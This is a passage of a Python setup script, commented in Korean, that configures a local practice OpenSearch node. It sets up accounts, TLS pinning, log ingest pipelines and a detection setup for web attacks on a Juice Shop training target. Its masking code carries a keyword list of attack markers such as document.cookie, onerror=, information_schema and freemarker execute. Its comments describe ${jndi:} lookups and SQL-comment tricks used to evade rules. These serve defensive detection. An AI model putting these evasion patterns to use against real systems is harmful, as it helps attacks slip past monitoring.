#!/usr/bin/env python3
"""Prepare the local practice OpenSearch node for ARTEX's OpenSearch log connection.

Run by scripts/opensearch-start.sh. Idempotent: accounts, roles, the
ingest pipeline and the index template are (re)applied; the clearly labelled
sample index is rebuilt relative to the current time. Every request is pinned to
the node's own certificate and verified against the CA made on this machine.
"""

import argparse
import base64
import hashlib
import http.client
import json
import os
import re
import ssl
import sys
import urllib.parse
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path

READER_USER = "artex_reader"
READER_ROLE = "artex_practice_reader"
WRITER_USER = "practice_writer"
WRITER_ROLE = "practice_log_writer"
PIPELINE = "practice-juice-shop"
LIVE_TEMPLATE, SAMPLE_TEMPLATE, OLD_TEMPLATE = "practice-juice-shop", "practice-sample", "practice-logs"
# Security Analytics detectors refuse index patterns, so the detector watches this
# alias. Its document-level monitor only keeps its place (the last sequence number it
# read) in the alias's write index, and moves on to the next one at a rollover: with
# no write index it keeps no place at all and never reads a new request. So the log
# shipper writes through the alias, into its write index, and ISM rolls a new write
# index over each day. The date-math name makes each rollover take that day's date.
LIVE_ALIAS = "practice-juice-shop"
LIVE_WRITE_INDEX = "<practice-juice-shop-{now/d}-000001>"
# 다른 웹 서버의 접속 로그(nginx·Apache·Caddy·Traefik·ECS 등)가 들어오는 별칭. 수집 파이프라인이 모양이 다른
# 로그를 탐지 규칙이 읽는 필드로 맞추므로(web_processors), 두 별칭을 같은 규칙으로 본다.
WEB_ALIAS = "practice-web-logs"
WEB_PIPELINE = WEB_TEMPLATE = "practice-web-logs"
WEB_DATASET, WEB_UNPARSED = "web.access", "web.unparsed"
WATCHED = (LIVE_ALIAS, WEB_ALIAS)
WRITE_INDEXES = {LIVE_ALIAS: LIVE_WRITE_INDEX, WEB_ALIAS: "<practice-web-logs-{now/d}-000001>"}
LIVE_ROLLOVER = re.compile(r"^practice-(?:juice-shop|web-logs)-\d{4}\.\d{2}\.\d{2}-\d{6}$")
ROLLOVER_POLICY = "artex-live-rollover"
# 웹 로그는 없는 날이 많으므로 날마다 빈 인덱스를 만들지 않게 이레마다 넘긴다.
WEB_ROLLOVER_POLICY, WEB_ROLLOVER_DAYS = "artex-web-rollover", 7
LOG_TYPE = "artex_web"
DETECTOR = "artex-practice-juice-shop"
RULES_DIR = Path(__file__).resolve().parent.parent / "lab" / "practice-opensearch" / "siem-rules"
# Reading findings by log type also looks the detector up.
FINDINGS_READ = ["cluster:admin/opensearch/securityanalytics/findings/get",
                 "cluster:admin/opensearch/securityanalytics/detector/search"]
SAMPLE_INDEX = "practice-sample-web"
# Log indexes are deleted after this many days so the node's disk does not fill up.
# The rolled-over request log indexes carry their own policy (rollover, then delete);
# this one covers OpenSearch's own security audit log and the daily request log
# indexes made before rollover (practice-juice-shop-<date>).
RETENTION_POLICY = "artex-log-retention"
RETENTION_PATTERNS = ["practice-juice-shop-2*", "practice-web-logs-2*", "security-auditlog-*"]
RETENTION_DEFAULT_DAYS = 90
TARGET = "juice-shop:3000"
DEMO_USERS = ("anomalyadmin", "kibanaro", "logstash", "readall", "snapshotrestore")


class Node:
    def __init__(self, host, port, tls, user=None, password=None, client_cert=False):
        self.host, self.port, self.tls, self.client_cert = host, port, tls, client_cert
        self.timeout = 60
        self.pin = hashlib.sha256(ssl.PEM_cert_to_DER_cert((tls / "node.pem").read_text())).hexdigest()
        self.auth = None
        if user is not None:
            self.auth = "Basic " + base64.b64encode(f"{user}:{password}".encode()).decode()

    def as_user(self, user, password):
        return Node(self.host, self.port, self.tls, user, password)

    def as_super_admin(self):
        # The client certificate named in plugins.security.authcz.admin_dn: the only
        # identity that may change reserved accounts. Its key never leaves the host.
        return Node(self.host, self.port, self.tls, client_cert=True)

    def call(self, method, path, body=None, ndjson=False, ok=(200, 201)):
        # The CA is made on this machine and the node certificate names localhost and
        # 127.0.0.1; the leaf pin on top rejects any other certificate that CA signed.
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.load_verify_locations(cafile=str(self.tls / "root-ca.pem"))
        if self.client_cert:
            ctx.load_cert_chain(str(self.tls / "admin.pem"), str(self.tls / "admin-key.pem"))
        conn = http.client.HTTPSConnection(self.host, self.port, context=ctx, timeout=self.timeout)
        try:
            conn.connect()
            if hashlib.sha256(conn.sock.getpeercert(binary_form=True)).hexdigest() != self.pin:
                sys.exit("OpenSearch 인증서가 이 기기에서 만든 인증서와 다릅니다. 중단합니다.")
            headers = {"Accept": "application/json"}
            if self.auth:
                headers["Authorization"] = self.auth
            data = None
            if body is not None:
                data = (body if isinstance(body, str) else json.dumps(body, ensure_ascii=False)).encode("utf-8")
                headers["Content-Type"] = "application/x-ndjson" if ndjson else "application/json"
            conn.request(method, path, body=data, headers=headers)
            res = conn.getresponse()
            raw = res.read()
        finally:
            conn.close()
        if res.status not in ok:
            sys.exit(f"{method} {path} 실패: HTTP {res.status} {raw[:400].decode(errors='replace')}")
        # Security Analytics echoes rule YAML with raw newlines inside JSON strings.
        return res.status, json.loads(raw, strict=False) if raw else {}


def env_file(path):
    values = {}
    for line in path.read_text().splitlines():
        if "=" in line:
            key, value = line.split("=", 1)
            values[key.strip()] = value.strip()
    return values


def accounts(node, dashboards_password):
    # The image's demo configuration creates these with the user name as password.
    # Installs made before this stack stopped using it still carry them.
    for user in DEMO_USERS:
        node.call("DELETE", f"/_plugins/_security/api/internalusers/{user}", ok=(200, 404))
    # kibanaserver is a reserved account: only the super-admin certificate may set it.
    node.as_super_admin().call("PUT", "/_plugins/_security/api/internalusers/kibanaserver",
                               {"password": dashboards_password, "description": "실습 Dashboards 서버 계정"})
    _, users = node.call("GET", "/_plugins/_security/api/internalusers")
    left = sorted(set(users) & set(DEMO_USERS))
    if left:
        sys.exit(f"데모 계정이 남아 있습니다: {', '.join(left)}")


def single_node(node):
    # One node cannot hold a replica, so every index that asks for one keeps the
    # cluster yellow for good and a real problem would look no different. New
    # indexes get none by default; the ones that already exist are changed here.
    # Most of them are protected system indexes, hence the super-admin certificate.
    node.call("PUT", "/_cluster/settings", {"persistent": {
        "cluster.default_number_of_replicas": 0,
        "plugins.index_state_management.history.number_of_replicas": 0,
    }})
    root = node.as_super_admin()
    _, indexes = root.call("GET", "/_cat/indices?format=json&h=index,rep&expand_wildcards=all")
    for index in indexes:
        if index.get("rep") not in ("0", None):
            root.call("PUT", f"/{index['index']}/_settings", {"index": {"number_of_replicas": 0}})


def health(node):
    _, state = node.call("GET", "/_cluster/health")
    return state.get("status"), state.get("unassigned_shards")


def newest_logged(logs):
    # The time of the last record the audit proxy wrote, read from the tail of each file.
    newest = None
    for name in ("audit.jsonl", "alerts.jsonl"):
        try:
            with open(logs / name, "rb") as handle:
                handle.seek(0, os.SEEK_END)
                handle.seek(max(0, handle.tell() - 65536))
                lines = handle.read().decode("utf-8", errors="replace").splitlines()
        except OSError:
            continue
        for line in reversed(lines):
            try:
                at = datetime.fromisoformat(json.loads(line)["timestamp"].replace("Z", "+00:00"))
            except (ValueError, KeyError, TypeError, AttributeError):
                continue
            newest = at if newest is None or at > newest else newest
            break
    return newest


def shipping(node, logs, settle=60, horizon_days=30):
    # Is what the proxy wrote actually reaching OpenSearch? The shipper keeps running
    # and keeps answering "ok" while every delivery times out, so compare the two ends:
    # the last record in the log files against the newest document in the index.
    # Records younger than `settle` seconds may simply not have been flushed yet, and
    # ones older than `horizon_days` may have been removed by the retention policy.
    logged = newest_logged(logs)
    if logged is None:
        return True, "기록 없음"
    age = (datetime.now(timezone.utc) - logged).total_seconds()
    if age < settle or age > horizon_days * 86400:
        return True, "정상"
    _, found = node.call("POST", f"/{LIVE_ALIAS}-*/_search?ignore_unavailable=true", {
        "size": 0, "aggs": {"newest": {"max": {"field": "@timestamp"}}}})
    millis = found.get("aggregations", {}).get("newest", {}).get("value")
    indexed = None if millis is None else datetime.fromtimestamp(millis / 1000, timezone.utc)
    if indexed is not None and (logged - indexed).total_seconds() <= 2:
        return True, "정상"
    stamp = "%Y-%m-%d %H:%M:%S UTC"
    return False, (f"기록 파일의 마지막 요청({logged.strftime(stamp)})이 OpenSearch 에 없습니다"
                   f"(OpenSearch 의 마지막: {indexed.strftime(stamp) if indexed else '없음'})")


def security(node, reader_password, writer_password):
    node.call("PUT", f"/_plugins/_security/api/roles/{READER_ROLE}", {
        "description": "ARTEX 실습 조회 전용: practice-* 읽기, 인덱스 이름 조회, 탐지 결과(findings) 읽기",
        # Read-only: lets ARTEX read Security Analytics findings as alert evidence.
        "cluster_permissions": FINDINGS_READ,
        "index_permissions": [
            {"index_patterns": ["practice-*"], "allowed_actions": ["read"]},
            # Index discovery resolves '*'; without this the whole listing is refused.
            {"index_patterns": ["*"], "allowed_actions": ["indices:admin/resolve/index"]},
        ],
    })
    node.call("PUT", f"/_plugins/_security/api/roles/{WRITER_ROLE}", {
        "description": "로그 수집기: practice-juice-shop-*, practice-web-logs-* 쓰기",
        "cluster_permissions": ["cluster_composite_ops", "cluster_monitor"],
        # Writes go through the alias into its write index; the writer makes no index of
        # its own, so a write before setup has made the alias fails (and is retried)
        # instead of creating a plain index that would take the alias's name.
        "index_permissions": [{"index_patterns": [name for alias in WATCHED for name in (alias, f"{alias}-*")],
                               "allowed_actions": ["crud", "indices:admin/mapping/put"]}],
    })
    for user, password, role, note in (
        (READER_USER, reader_password, READER_ROLE, "ARTEX 로그 연결(조회 전용)"),
        (WRITER_USER, writer_password, WRITER_ROLE, "Fluent Bit 실습 로그 수집기"),
    ):
        node.call("PUT", f"/_plugins/_security/api/internalusers/{user}", {"password": password, "description": note})
        node.call("PUT", f"/_plugins/_security/api/rolesmapping/{role}", {"users": [user]})


KEYWORD = {"type": "keyword", "ignore_above": 2048}

# 탐지 규칙이 대소문자를 바꾸거나 한 번 더 인코딩한 페이로드도 보도록, 수집 파이프라인이 경로·쿼리·본문 필드의
# 정규화한 사본을 더한다(원래 필드는 그대로 둔다). 새로 들어오는 로그에만 붙으므로 다시 색인할 필요가 없다.
# 정규화: % 인코딩을 두 번 풀고(뒤에 16진수 두 자리가 없는 % 는 글자 그대로), 소문자로 바꾸고, 이어진 공백을
# 공백 하나로 바꾼다.
NORMALIZED = {"path": "path_norm", "query": "query_norm", "body_fields": "body_fields_norm"}
_STRAY_PERCENT = r"%(?![0-9A-Fa-f]{2})"
# 정규화한 사본에서 SQL 주석까지 걷어 낸 사본. SQL 규칙만 위의 사본과 함께 본다. 한 사본에서 걷어 내면 공격 앞뒤에
# /* 와 */ 를 붙여 규칙에서 숨길 수 있다.
# 주석인지는 데이터베이스와 앞뒤 글에 달려 있다. 따옴표 안이나 다른 매개변수의 # 와 -- 는 주석이 아니고, /*!50000 */ 안은
# MySQL 만, /*M!100000 */ 안은 MariaDB 만 실행한다. 한 가지로만 읽으면 그 글자를 넣어 공격을 지울 수 있으므로, 읽는
# 방법에 따라 달라지는 값은 목록으로 모두 남긴다. 규칙은 그 가운데 하나만 맞아도 걸린다.
UNCOMMENTED = {"path": "path_sql", "query": "query_sql", "body_fields": "body_fields_sql"}
SQL_MARK, SQL_BLOCK, SQL_LINE = r"/\*m?!\d*", r"(?s)/\*.*?\*/", r"(?:#|--)[^\n]*\n"
# uncommented() 와 같은 일을 한다. 정규식으로 지우면 닫지 않은 /* 나 줄이 바뀌지 않는 # 를 늘어놓은 요청 하나가 글자 수의
# 제곱만큼 시간을 쓴다.
SQL_SCRIPT = """
// 실행되는 주석의 표시만 떼고 안의 구문은 남긴다.
String unmarked(String text) {
  StringBuilder out = new StringBuilder();
  int copied = 0;
  for (int at = text.indexOf('/*'); at >= 0; at = text.indexOf('/*', at + 2)) {
    int end = text.startsWith('m', at + 2) ? at + 3 : at + 2;
    if (!text.startsWith('!', end)) { continue; }
    end++;
    while (end < text.length() && text.charAt(end) >= (char)'0' && text.charAt(end) <= (char)'9') { end++; }
    out.append(text.substring(copied, at)).append(' ');
    copied = end;
  }
  return out.append(text.substring(copied)).toString();
}
String withoutBlocks(String text) {
  StringBuilder out = new StringBuilder();
  int copied = 0, last = text.lastIndexOf('*/');
  for (int at = text.indexOf('/*'); at >= 0 && at + 2 <= last; at = text.indexOf('/*', copied)) {
    out.append(text.substring(copied, at)).append(' ');
    copied = text.indexOf('*/', at + 2) + 2;
  }
  return out.append(text.substring(copied)).toString().replace('*/', ' ');
}
String withoutLines(String text) {
  StringBuilder out = new StringBuilder();
  int copied = 0;
  for (int end = text.indexOf('\n'); end >= 0; end = text.indexOf('\n', copied)) {
    int at = copied;
    while (at < end && !text.startsWith('#', at) && !text.startsWith('--', at)) { at++; }
    out.append(text.substring(copied, at)).append(at < end ? ' ' : '\n');
    copied = end + 1;
  }
  return out.append(text.substring(copied)).toString();
}
// 이어진 공백을 하나로.
String spaced(String text) {
  StringBuilder out = new StringBuilder();
  boolean blank = false;
  for (int i = 0; i < text.length(); i++) {
    char c = text.charAt(i);
    boolean space = c == (char)' ' || (c >= (char)'\t' && c <= (char)'\r');
    if (!space) { out.append(c); } else if (!blank) { out.append(' '); }
    blank = space;
  }
  return out.toString();
}
String text = ctx.get(params.from);
List found = [];
for (start in [unmarked(text), text]) {
  String bare = withoutBlocks(start);
  for (reading in [spaced(withoutLines(bare)), spaced(bare)]) { if (!found.contains(reading)) { found.add(reading); } }
}
ctx.put(params.to, found.size() > 1 ? found : found.get(0));
"""


def normalize_processors(source):
    """source 의 두 사본을 만드는 수집 파이프라인 처리기. normalized() 와 uncommented() 와 같은 일을 한다."""
    norm, sql = NORMALIZED[source], UNCOMMENTED[source]

    def swap(pattern, replacement):
        return {"gsub": {"field": norm, "pattern": pattern, "replacement": replacement, "ignore_missing": True}}

    escape = swap(_STRAY_PERCENT, "%25")
    decode = {"urldecode": {"field": norm, "ignore_missing": True}}
    return [{"set": {"if": f"ctx.{source} != null", "field": norm, "value": "{{{" + source + "}}}"}},
            escape, decode, escape, decode, {"lowercase": {"field": norm, "ignore_missing": True}},
            {"script": {"if": f"ctx.{norm} != null", "lang": "painless", "source": SQL_SCRIPT, "params": {"from": norm, "to": sql}}},
            swap(r"\s+", " ")]


def _decoded(value):
    for _ in range(2):
        value = urllib.parse.unquote_plus(re.sub(_STRAY_PERCENT, "%25", value))
    return value.lower()


def normalized(value):
    """수집 파이프라인(normalize_processors)이 만드는 값. 규칙 검사가 이벤트에 같은 필드를 붙일 때 쓰고,
    lab/practice-opensearch/tests/live_rules.py 가 실제 파이프라인의 결과와 같은지 확인한다."""
    return re.sub(r"\s+", " ", _decoded(value), flags=re.ASCII)


def uncommented(value):
    """수집 파이프라인(SQL_SCRIPT)이 만드는, SQL 주석까지 걷어 낸 값. 읽는 방법에 따라 달라지면 그 값들의 목록이다."""
    def drop(pattern, text):
        return re.sub(pattern, " ", text, flags=re.ASCII)

    text, found = _decoded(value), []
    for start in (drop(SQL_MARK, text), text):
        bare = drop(r"\*/", drop(SQL_BLOCK, start))
        found += [drop(r"\s+", reading) for reading in (drop(SQL_LINE, bare), bare)]
    found = list(dict.fromkeys(found))
    return found if len(found) > 1 else found[0]


def with_normalized(event):
    """OpenSearch 에 들어간 모양의 이벤트: 감사 프록시가 남긴 이벤트에 수집 파이프라인이 더하는 정규화 필드."""
    out = dict(event)
    for source in NORMALIZED:
        if isinstance(event.get(source), str):
            out[NORMALIZED[source]] = normalized(event[source])
            out[UNCOMMENTED[source]] = uncommented(event[source])
    return out


def index_mappings():
    """감사 로그 인덱스(실제·샘플) 매핑. 탐지 규칙이 쓰는 필드는 여기 있어야 한다
    (lab/practice-opensearch/tests 가 확인한다)."""
    keyword = KEYWORD
    return {
        "dynamic_templates": [{"strings": {"match_mapping_type": "string", "mapping": keyword}}],
        "properties": {
            "@timestamp": {"type": "date"}, "timestamp": {"type": "date"}, "received_at": {"type": "date"},
            "event": {"properties": {"dataset": {"type": "keyword"}}},
            "id": keyword, "target": keyword, "path": keyword, "query": keyword, "method": keyword, "status": {"type": "integer"},
            # 감사 프록시가 넘겨준 응답 본문 크기. 상태 코드와 함께 공격이 거부됐는지 데이터를 받아 갔는지 가른다.
            "response_bytes": {"type": "long"},
            # 감사 프록시가 JSON 본문에서 남긴 필드(이름=값&...): 로그인 email, 피드백 comment, 공격으로 보이는 값.
            "body_fields": keyword, "body_too_large": {"type": "boolean"},
            # 수집 파이프라인이 더하는 정규화 사본(NORMALIZED, UNCOMMENTED). 탐지 규칙이 대소문자·인코딩·주석 우회를 볼 때 쓴다.
            "path_norm": keyword, "query_norm": keyword, "body_fields_norm": keyword,
            "path_sql": keyword, "query_sql": keyword, "body_fields_sql": keyword,
            "action": keyword, "event_kind": keyword, "artex_verification_id": keyword, "source_ip": {"type": "ip"},
            # 감사 프록시가 믿는 앞단을 거친 요청의 앞단 주소, 그리고 요청에 있던 X-Forwarded-For 원문.
            "peer_ip": {"type": "ip"}, "forwarded_for": keyword,
            "user": keyword, "session": keyword, "user_agent": keyword,
            "message": {"type": "text"}, "sample": {"type": "boolean"},
            # 지역별 출처 패널용. 실제 로그는 사설 IP라 비어 있고, 샘플 데이터가 채운다.
            "geo": {"properties": {
                "country_iso": keyword, "country_name": keyword, "city": keyword,
                "location": {"type": "geo_point"}}},
        },
    }


# 웹 서버 로그에서 규칙이 읽는 필드를 찾는 이름들. 앞의 것부터 본다. 점은 안쪽 필드다.
# nginx JSON(변수 이름 그대로) · ECS(Filebeat, Elastic Agent) · Caddy · Traefik · Fluent Bit 의 nginx·apache2 파서.
WEB_NAMES = {
    "request": ["request"],  # "GET /a?b=c HTTP/1.1"
    "uri": ["request_uri", "request.uri", "url.original", "RequestPath"],  # 경로와 쿼리가 함께 있는 값
    "method": ["method", "request_method", "http.request.method", "request.method", "RequestMethod"],
    # 위의 값이 없을 때만 본다. nginx 의 $uri 와 $args 는 서버가 안에서 주소를 바꾼 뒤의 값이라 들어온 주소와 다를 수 있다.
    "path": ["uri", "path", "url.path"],
    "query": ["query", "url.query", "query_string", "args"],
    "status": ["status", "http.response.status_code", "DownstreamStatus", "code"],
    "response_bytes": ["response_bytes", "body_bytes_sent", "http.response.body.bytes", "bytes_sent", "DownstreamContentSize", "size"],
    "source_ip": ["source_ip", "remote_addr", "client.ip", "source.ip", "request.client_ip", "request.remote_ip",
                  "ClientHost", "remote", "remote_ip", "client_ip"],
    # Fluent Bit 의 nginx·apache2 파서가 접속한 주소를 담는 이름. 다른 로그에서는 요청의 Host 헤더, 곧 서버의 주소다.
    "host": ["host"],
    "user_agent": ["user_agent.original", "user_agent", "http_user_agent", "request.headers.User-Agent", "request_User-Agent", "agent"],
    "user": ["user.name", "user", "remote_user", "user_id", "ClientUsername"],
    "target": ["target", "url.domain", "http_host", "request.host", "RequestHost", "server_name"],
    "time": ["time_iso8601", "time_local", "StartUTC", "ts", "time", "timestamp", "@timestamp"],
}
# 보내는 쪽이 이미 규칙의 이름으로 넣었으면 그대로 두는 필드.
WEB_KEEP = ["message", "log_file", "log_offset", "body_fields", "session", "action", "forwarded_for", "artex_verification_id"]
# 접속 로그 한 줄: nginx 기본 형식(combined)과 Apache common·combined, 앞에 가상 호스트가 붙은 것까지. 출발지에 포트가 붙은
# 것(203.0.113.5:52341, [2001:db8::1]:443)은 둘째 자리가 비었을 때만 읽는다. 그러지 않으면 둘째 자리의 주소를 출발지로 읽을 수 있다.
WEB_LINE = (r'^(?:(?:%{NOTSPACE:web_line.target} )?%{IP:web_line.source_ip} %{NOTSPACE}'
            r'|(?:%{NOTSPACE:web_line.target} )?\[?%{IP:web_line.source_ip}\]?(?::%{POSINT})? -) %{WEBUSER:web_line.user} '
            r'\[%{HTTPDATE:web_line.time_local}\] "%{WEBQUOTED:web_line.request}" %{INT:web_line.status} '
            r'(?:%{INT:web_line.response_bytes}|-)(?: "%{WEBQUOTED}" "%{WEBQUOTED:web_line.user_agent}")?')
# 저장하기 전에 값을 가리는 이름들. 소문자로 바꾸고 user[pw]·user-pw·user.pw 를 user_pw 로 맞춘 뒤 비교한다.
# 실습 감사 프록시의 SENSITIVE_PARAM 보다 좁게 잡는다. 거기서는 이름에 code 나 auth 만 들어 있어도 가리는데,
# 다른 사이트에서는 goodsCode·author 같은 흔한 매개변수까지 가려져 그 자리에 든 공격을 규칙이 보지 못한다.
WEB_SECRETS = {
    # 이름 어디에 있어도 가린다(_ 는 빼고 비교한다).
    "anywhere": ["password", "passwd", "passphrase", "passcode", "token", "secret", "apikey", "accesskey", "privatekey",
                 "credential", "cookie", "sessionid", "sessid", "sessionkey", "signature", "jwt", "saml", "assertion",
                 "authorization", "authcode", "authkey", "verificationcode", "verifycode", "jumin", "cardno", "cardnum"],
    # 아래는 이름을 낱말로 나눠 본다. 대문자가 시작하는 자리(userPin)도 경계이고, 낱말 끝의 숫자(cvv2)는 뗀다.
    # 이웃한 두 낱말은 이어서도 본다(passConfirm 과 cert_no 는 passconfirm 과 certno).
    # 낱말 가운데 이것이 있으면 가린다(userPwdConfirm).
    "words": ["pwd", "pw", "pswd", "otp", "ssn", "cvv", "cvc", "hmac", "phpsid", "passconfirm", "passcheck", "passchk"],
    # 마지막 낱말이 이렇게 끝나면 가린다(userpwd, x-goog-sig).
    "ends": ["pwd", "pw", "pswd", "pwchk", "pwcheck", "pwconfirm", "pass", "otp", "sig", "auth", "session", "hmac"],
    # 번호나 토큰만 들어가는 값의 이름. 마지막 낱말이 이것이면 공격 구문이 없는 값만 가린다. 다른 뜻으로도 쓰는 이름이라
    # (sid1 은 뉴스 분류 번호이기도 하다) 그 자리에 든 공격은 규칙이 보게 남긴다. 규칙이 읽지 않는 자리에서는 모두 가린다.
    "numbers": ["pin", "sid", "rrn", "rrno", "ihidnum", "pincode", "pinno", "pinnum", "certno", "certnum", "certcode", "crtfcno",
                "authno", "authnum", "otpno", "otpnum", "smscode", "smsno", "crdno", "crdnum"],
    # 상품 코드나 파일 이름에도 쓰는 이름이라, 값이 여덟 자 이상의 토큰 모양일 때만 가린다. 공격 구문은 그대로 남는다.
    "tokens": ["code", "key", "ticket", "rememberme"],
    # 규칙이 이 낱말만으로 찾는 공격. 글자만으로 되어 있어 번호나 토큰처럼 보이지만(sid=information_schema.tables) 가리지 않는다.
    "attacks": ["information_schema", "javascript:", "document.cookie", "onerror=", "onload=", "onmouseover=", "win.ini", "boot.ini",
                "_memberaccess", "u0022java", "freemarker.template.utility.execute"],
    # 요청한 쪽이 마음대로 적을 수 있고 규칙이 읽는 필드의 끝 이름. 여기 든 JSON 은 공격 구문이 없는 값만 가린다.
    "read": sorted({name.rsplit(".", 1)[-1].lower() for field in ("request", "uri", "path", "query") for name in WEB_NAMES[field]}
                   | {"body_fields"}),
    "query": sorted({name.rsplit(".", 1)[-1].lower() for name in WEB_NAMES["query"]}),
}
WEB_MASK_FAILED = "[비밀값을 가리지 못해 원문을 저장하지 않았습니다]"
# 웹 로그의 비밀값을 *** 로 바꾼다. 필드를 나누기 전에 원문부터 가려야 나뉜 필드와 정규화 사본에도 남지 않는다.
# 가리는 곳: 주소와 본문의 이름=값, 한 줄 로그의 이름="값", JSON 의 "이름": 값(헤더 포함, 글자열 안의 JSON 까지),
# 주소의 사용자:비밀번호@.
# 가리기로 공격을 숨기지 못하게 한다. 매개변수의 이름이 비밀값이면 값을 모두 가리지만, 이름이 다른 값 안이나 경로에서
# 나왔으면 공격 구문이 없는 값만 가린다. 그러지 않으면 /token=a/../ 나 q=token=<script> 로 뒤의 공격을 숨길 수 있다.
# ${ 가 든 값은(인코딩한 것도) 어디서나 그대로 둔다. ${jndi:…} 는 어느 필드에 있어도 공격이고, 규칙은 User-Agent 도 본다.
# 규칙이 읽지 않는 필드(본문, 참조 주소)에서는 이름이 어디서 나왔든 값을 모두 가린다.
# 정규식을 쓰지 않는다. Painless 의 정규식은 긴 줄에서 멈추고, 처리기(gsub)의 정규식은 공격자가 만든 줄 하나로
# 스택을 넘겨 노드를 세울 수 있다.
WEB_MASK_SCRIPT = r"""
boolean among(String text, int at, String chars) {
  return at >= 0 && at < text.length() && chars.indexOf(text.substring(at, at + 1)) >= 0;
}
String plain(String name) {
  return name.toLowerCase().replace('%5b', '_').replace('%5d', '').replace('%5f', '_').replace('%2d', '_').replace('%2e', '_')
    .replace('[', '_').replace(']', '').replace('-', '_').replace('.', '_');
}
// userPin 을 user_Pin 으로. %5F 같은 인코딩은 건드리지 않는다.
String spaced(String name) {
  StringBuilder out = new StringBuilder();
  boolean small = false;
  for (int i = 0; i < name.length(); i++) {
    char c = name.charAt(i);
    boolean upper = Character.isUpperCase(c);
    if (upper && small) { out.append('_'); }
    int end = c == (char)'%' ? (int)Math.min(i + 3, name.length()) : i + 1;
    out.append(name.substring(i, end));
    small = !upper && c != (char)'%';
    i = end - 1;
  }
  return out.toString();
}
// 이름이 어떤 비밀값인지. 3: 늘 가린다. 2: 공격 구문이 없는 값만 가린다. 1: 토큰 모양의 값만 가린다. 0: 비밀값이 아니다.
// -1: sid 로 끝나는 이름. 세션 번호(usersid)이기도 하고 글 번호(newsid)이기도 해서, 글자가 섞인 긴 토큰만 가린다.
int kind(String raw, Map names) {
  String name = plain(spaced(raw));
  String joined = name.replace('_', '');
  for (word in names.anywhere) { if (joined.contains(word)) { return 3; } }
  String last = '', pair = '';
  int from = 0;
  while (from < name.length()) {
    int end = name.indexOf('_', from);
    if (end < 0) { end = name.length(); }
    int cut = end;
    while (cut > from && Character.isDigit(name.charAt(cut - 1))) { cut--; }
    if (cut > from) {
      pair = last + name.substring(from, cut);
      last = name.substring(from, cut);
      if (names.words.contains(last) || names.words.contains(pair)) { return 3; }
    }
    from = end + 1;
  }
  for (word in names.ends) { if (last.endsWith(word)) { return 3; } }
  if (names.numbers.contains(last) || names.numbers.contains(pair)) { return 2; }
  // goodsCode 는 상품 코드로 본다. code 는 _ 나 - 로 떨어져 있을 때만 본다.
  if (last == 'code' && !('_' + plain(raw)).endsWith('_code')) { return 0; }
  if (names.tokens.contains(last) || names.tokens.contains(pair)) { return 1; }
  return last.endsWith('sid') ? -1 : 0;
}
// 토큰 모양인지. 띄어 쓴 말(+)이나 낱말 하나(INVALID_REQUEST)는 아니다. / 나 . 이 있으면 경로나 파일 이름(../, /etc,
// img/a.png)일 수 있어 대문자, 소문자, 숫자가 모두 있거나, 점으로 나뉜 조각이 모두 길고 숫자가 들었을 때만 토큰으로 본다.
boolean tokenLike(String value) {
  String text = value.replace('%2f', '/').replace('%2F', '/').replace('%3d', '=').replace('%3D', '=').replace('%2b', '-').replace('%2B', '-');
  if (text.length() < 8 || text.startsWith('/') || text.contains('..')) { return false; }
  boolean slash = false, dot = false, digit = false, upper = false, lower = false;
  // part: 이 조각이 시작한 자리. numbered: 이 조각에 숫자가 있다. parts: 지나온 조각이 모두 길고 숫자가 들었다.
  int part = 0;
  boolean numbered = false, parts = true;
  for (int i = 0; i < text.length(); i++) {
    char c = text.charAt(i);
    if (c == (char)'/') { slash = true; }
    else if (c == (char)'.') { dot = true; parts = parts && numbered && i - part >= 10; part = i + 1; numbered = false; }
    else if (Character.isDigit(c)) { digit = true; numbered = true; }
    else if (Character.isUpperCase(c)) { upper = true; }
    else if (Character.isLetter(c)) { lower = true; }
    else if (!among(text, i, '_~=-')) { return false; }
  }
  if (slash && dot) { return false; }
  if (dot && parts && numbered && text.length() - part >= 10) { return true; }
  return slash || dot ? digit && upper && lower : digit || (upper && lower);
}
// % 인코딩을 한 번 푼다. ${ 를 찾는 데만 쓰므로 한 바이트 글자만 맞으면 된다.
String decoded(String text) {
  if (text.indexOf('%') < 0) { return text; }
  StringBuilder out = new StringBuilder();
  for (int i = 0; i < text.length(); i++) {
    char c = text.charAt(i);
    int high = c == (char)'%' && i + 2 < text.length() ? Character.digit(text.charAt(i + 1), 16) : -1;
    int low = high < 0 ? -1 : Character.digit(text.charAt(i + 2), 16);
    if (low >= 0) { c = (char)(high * 16 + low); i += 2; }
    out.append(c);
  }
  return out.toString();
}
// 공격 구문에 쓰는 글자가 없는 값.
boolean harmless(String value) {
  // php:// 와 file:// 은 / 앞에서 잘려 php: 만 온다.
  if (value.contains('..') || value.endsWith(':') || value.toLowerCase().endsWith('%3a')) { return false; }
  for (int i = 0; i < value.length(); i++) {
    if (value.charAt(i) <= (char)' ' || among(value, i, '<>\'"`(){}[]\\/*;+&')) { return false; }
    if (value.charAt(i) == (char)'%') {
      if (i + 3 > value.length() || !['21', '23', '24', '26', '2c', '2d', '3a', '3d', '3f', '40', '5e', '5f', '7c', '7e']
          .contains(value.substring(i + 1, i + 3).toLowerCase())) { return false; }
      i += 2;
    }
  }
  return true;
}
boolean digits(String value) {
  for (int i = 0; i < value.length(); i++) { if (!Character.isDigit(value.charAt(i))) { return false; } }
  return true;
}
// 이 값을 가릴지. sure: 그 이름의 값이 분명하다. 이름이 다른 값 안이나 경로에서 나왔으면 아니다.
// free: 규칙이 읽지 않는 자리라 가려도 숨는 공격이 없다. 규칙은 두 번 푼 값도 보므로 공격도 두 번 풀어 찾는다.
boolean hide(int kind, String value, boolean sure, boolean free, Map names) {
  if (kind < 0 && (value.length() < 16 || digits(value))) { return false; }
  String read = decoded(decoded(value));
  if ((kind > 1 && free) || (kind == 3 && sure)) { return !read.contains('${'); }
  if (!tokenLike(value) && !(kind > 1 && harmless(value))) { return false; }
  read = read.toLowerCase();
  for (word in names.attacks) { if (read.contains(word)) { return false; } }
  return true;
}
// http:// 로 시작하는 전체 주소인지. 대문자(HTTP://)로 적어도, 다른 이름(ftp://)이어도 받는 서버가 있다.
boolean full(String text, int at) {
  int i = at;
  while (i < text.length() && (Character.isLetterOrDigit(text.charAt(i)) || among(text, i, '+-.'))) { i++; }
  return i > at && (text.startsWith('://', i) || text.startsWith(':\\/\\/', i));
}
// 요청한 쪽이 적은 글이 그대로 들고 규칙이 읽는 필드인지. original 은 주소(url.original)일 수도 로그 원문(event.original)일
